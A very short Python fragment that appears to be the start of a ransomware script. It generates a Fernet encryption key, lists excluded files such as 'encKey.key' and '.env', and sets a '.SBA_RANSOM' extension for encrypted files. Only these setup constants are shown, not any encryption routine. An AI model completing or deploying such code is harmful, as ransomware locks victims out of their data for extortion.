from cryptography.fernet import Fernet

FILES = []
KEY = Fernet.generate_key()
EXCLUDED_FILES = {
  "/src/*",
  "encKey.key",
  ".gitignore",
  ".env"
}
EXT = ".SBA_RANSOM"